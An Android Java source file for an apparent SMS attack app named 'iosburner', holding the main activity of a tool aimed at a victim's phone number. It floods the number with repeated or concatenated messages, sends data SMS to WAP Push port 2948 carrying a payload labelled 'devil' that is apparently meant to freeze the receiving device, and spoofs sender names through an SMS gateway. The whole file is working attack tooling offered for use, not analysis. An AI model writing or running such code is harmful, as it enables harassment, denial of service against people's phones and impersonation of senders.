package com.eni.iosburner;

import android.Manifest;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.telephony.SmsManager;
import android.util.Log;
import android.view.View;
import android.widget.*;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.IOException;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends AppCompatActivity implements View.OnClickListener {

    private static final String TAG = "Main";
    private static final int SMS_PERMISSION_CODE = 1001;

    private EditText inputNumber, inputMessage, inputSender;
    private Spinner spinnerMode, spinnerSegments;
    private CheckBox chkFreeze, chkConcat;
    private Button btnSend, btnStop;
    private TextView tvStatus, tvProgress;

    private ExecutorService executorService;
    private boolean isRunning = false;
    private int totalSent = 0;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        inputNumber = findViewById(R.id.edit_text_number);
        inputMessage = findViewById(R.id.edit_text_message);
        inputSender = findViewById(R.id.edit_text_sender);
        spinnerMode = findViewById(R.id.spinner_mode);
        chkFreeze = findViewById(R.id.checkbox_freeze);
        chkConcat = findViewById(R.id.checkbox_concat);
        spinnerSegments = findViewById(R.id.spinner_segments);
        btnSend = findViewById(R.id.button_send);
        btnStop = findViewById(R.id.button_stop);
        tvStatus = findViewById(R.id.text_status);
        tvProgress = findViewById(R.id.text_progress);

        // إعداد القوائم المنسدلة
        ArrayAdapter<String> modeAdapter = new ArrayAdapter<>(this, android.R.layout.simple_spinner_item,
                new String[]{"Normal SMS", "Fragmented Freeze (WAP Push)", "Concatenation"});
        modeAdapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        spinnerMode.setAdapter(modeAdapter);

        ArrayAdapter<Integer> segmentAdapter = new ArrayAdapter<>(this, android.R.layout.simple_spinner_item,
                new Integer[]{2, 5, 10, 50, 100});
        segmentAdapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        spinnerSegments.setAdapter(segmentAdapter);

        btnSend.setOnClickListener(this);
        btnStop.setOnClickListener(this);
    }

    @Override
    public void onClick(View v) {
        if (v.getId() == R.id.button_send) {
            if (isRunning) {
                stopSending();
            } else {
                checkPermissionAndStart();
            }
        } else if (v.getId() == R.id.button_stop) {
            stopSending();
        }
    }

    private void checkPermissionAndStart() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, new String[]{Manifest.permission.SEND_SMS}, SMS_PERMISSION_CODE);
        } else {
            startSending();
        }
    }

    private void startSending() {
        String number = inputNumber.getText().toString().trim();
        String message = inputMessage.getText().toString();
        String senderName = inputSender.getText().toString().trim();
        int segments = spinnerSegments.getSelectedItem() != null ? (Integer) spinnerSegments.getSelectedItem() : 1;
        boolean isFreeze = chkFreeze.isChecked();
        boolean isConcat = chkConcat.isChecked();

        if (!Payloads.isValidNumber(number)) {
            Toast.makeText(this, "رقم غير صالح", Toast.LENGTH_SHORT).show();
            return;
        }

        isRunning = true;
        totalSent = 0;
        tvStatus.setText("Status: Running...");
        tvProgress.setText("Sent: 0");

        executorService = Executors.newFixedThreadPool(5);

        new Thread(() -> {
            try {
                if (isFreeze) {
                    sendFragmentedFreeze(number, segments);
                } else if (isConcat) {
                    sendConcatenatedSMS(number, message, segments);
                } else {
                    if (!senderName.isEmpty()) {
                        sendSpoofedSMS(number, senderName, message, segments);
                    } else {
                        sendNormalSMS(number, message, segments);
                    }
                }

                runOnUiThread(() -> {
                    Toast.makeText(MainActivity.this, "تم الانتهاء! أُرسل " + totalSent + " رسالة", Toast.LENGTH_LONG).show();
                    tvStatus.setText("Status: Completed");
                    isRunning = false;
                });

            } catch (Exception e) {
                Log.e(TAG, "Error", e);
                runOnUiThread(() -> {
                    Toast.makeText(MainActivity.this, "خطأ: " + e.getMessage(), Toast.LENGTH_LONG).show();
                    tvStatus.setText("Status: Error");
                    isRunning = false;
                });
            }
        }).start();
    }

    private void stopSending() {
        isRunning = false;
        if (executorService != null) executorService.shutdownNow();
        Toast.makeText(this, "تم الإيقاف", Toast.LENGTH_SHORT).show();
        tvStatus.setText("Status: Stopped");
    }

    private void incrementProgress() {
        totalSent++;
        runOnUiThread(() -> tvProgress.setText("Sent: " + totalSent));
    }

    // --- أوضاع الإرسال ---

    private void sendNormalSMS(String number, String message, int segments) {
        SmsManager smsManager = SmsManager.getDefault();
        for (int i = 0; i < segments; i++) {
            if (!isRunning) break;
            smsManager.sendTextMessage(number, null, message, null, null);
            incrementProgress();
            try { Thread.sleep(100); } catch (InterruptedException ignored) {}
        }
    }

    private void sendFragmentedFreeze(String number, int segments) {
        SmsManager smsManager = SmsManager.getDefault();
        short port = 2948; // منفذ WAP Push

        for (int i = 0; i < segments; i++) {
            if (!isRunning) break;
            try {
                // إرسال الحمولة الشيطانية كـ Data SMS
                smsManager.sendDataMessage(number, null, port, Payloads.PAYLOAD_DEVIL_WIDE, null, null);
                incrementProgress();
                Thread.sleep(150); 
            } catch (Exception e) {
                Log.e(TAG, "Freeze Error", e);
            }
        }
    }

    private void sendConcatenatedSMS(String number, String message, int segments) {
        SmsManager smsManager = SmsManager.getDefault();
        
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < segments; i++) {
            sb.append(message).append(" ");
        }
        
        ArrayList<String> parts = smsManager.divideMessage(sb.toString());
        
        if (!isRunning) return;
        
        smsManager.sendMultipartTextMessage(number, null, parts, null, null);
        
        for (int i = 0; i < parts.size(); i++) {
            incrementProgress();
        }
    }

    private void sendSpoofedSMS(String number, String senderName, String message, int segments) {
        // رابط تجريبي لبوابة رسائل
        String url = "https://api.smsgateway.me/api/v4/Sms/Send?apikey=YOUR_API_KEY&number=" + number + "&message=" + message + "&sendername=" + senderName;

        for (int i = 0; i < segments; i++) {
            if (!isRunning) break;
            try {
                sendHttpRequest(url);
                incrementProgress();
                Thread.sleep(200);
            } catch (Exception e) {
                Log.e(TAG, "Spoof Error", e);
            }
        }
    }

    private void sendHttpRequest(String urlString) {
        try {
            URL url = new URL(urlString);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.connect();
            int responseCode = conn.getResponseCode();
            Log.d(TAG, "HTTP Response: " + responseCode);
        } catch (IOException e) {
            Log.e(TAG, "HTTP Error", e);
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == SMS_PERMISSION_CODE && grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
            startSending();
        }
    }
}
